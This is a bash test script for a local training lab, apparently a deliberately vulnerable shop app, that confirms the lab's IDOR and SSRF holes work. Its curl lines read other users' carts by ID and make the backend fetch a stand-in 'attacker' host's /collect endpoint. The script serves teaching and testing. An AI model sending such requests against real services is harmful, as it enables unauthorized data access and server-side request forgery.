#!/bin/bash

# Mega Shop Lab - Quick Test Script
# This script validates that the vulnerability lab is working correctly

echo "🧪 Mega Shop Security Lab - Test Suite"
echo "======================================="

# Wait for services to be ready
echo "⏳ Waiting for services to start..."
sleep 10

# Test 1: Backend Health Check
echo -e "\n🔍 Test 1: Backend Health Check"
curl -s "http://localhost:8080/health" | grep -q "healthy" && echo "✅ Backend is healthy" || echo "❌ Backend health check failed"

# Test 2: Frontend Accessibility
echo -e "\n🔍 Test 2: Frontend Access"
curl -s -o /dev/null -w "%{http_code}" "http://localhost:8080/" | grep -q "200" && echo "✅ Frontend is accessible" || echo "❌ Frontend access failed"

# Test 3: IDOR Vulnerability Test
echo -e "\n🔍 Test 3: IDOR Vulnerability (Alice's Cart)"
IDOR_RESULT=$(curl -s "http://localhost:8080/cart?cart_id=alice")
echo "$IDOR_RESULT" | grep -q "alice" && echo "✅ IDOR vulnerability confirmed - Alice's cart accessible" || echo "❌ IDOR test failed"

# Test 4: IDOR Vulnerability Test (Bob's Cart)
echo -e "\n🔍 Test 4: IDOR Vulnerability (Bob's Cart)"
IDOR_RESULT2=$(curl -s "http://localhost:8080/cart?cart_id=bob")
echo "$IDOR_RESULT2" | grep -q "bob" && echo "✅ IDOR vulnerability confirmed - Bob's cart accessible" || echo "❌ IDOR test failed"

# Test 5: Attacker Server Accessibility
echo -e "\n🔍 Test 5: Attacker Server Access"
curl -s -o /dev/null -w "%{http_code}" "http://localhost:8003/" | grep -q "200" && echo "✅ Attacker server is accessible" || echo "❌ Attacker server access failed"

# Test 6: SSRF Vulnerability Test
echo -e "\n🔍 Test 6: SSRF Vulnerability Test"
SSRF_RESULT=$(curl -s "http://localhost:8080/fetch?url=http://attacker:8003/collect")
echo "$SSRF_RESULT" | grep -q "attacker received it" && echo "✅ SSRF vulnerability confirmed - Backend can reach attacker" || echo "❌ SSRF test failed"

echo -e "\n🎯 Test Summary"
echo "==============="
echo "If all tests show ✅, your vulnerability lab is ready!"
echo -e "\n📋 Next Steps:"
echo "1. Open http://localhost:8080 in your browser"
echo "2. Try the IDOR attacks: curl \"http://localhost:8080/cart?cart_id=alice\""
echo "3. Try the SSRF attacks: curl \"http://localhost:8080/fetch?url=http://attacker:8003/collect\""
echo "4. Check attacker logs: docker logs mega-shop-attacker"
echo -e "\n⚠️  Remember: This is for educational purposes only!"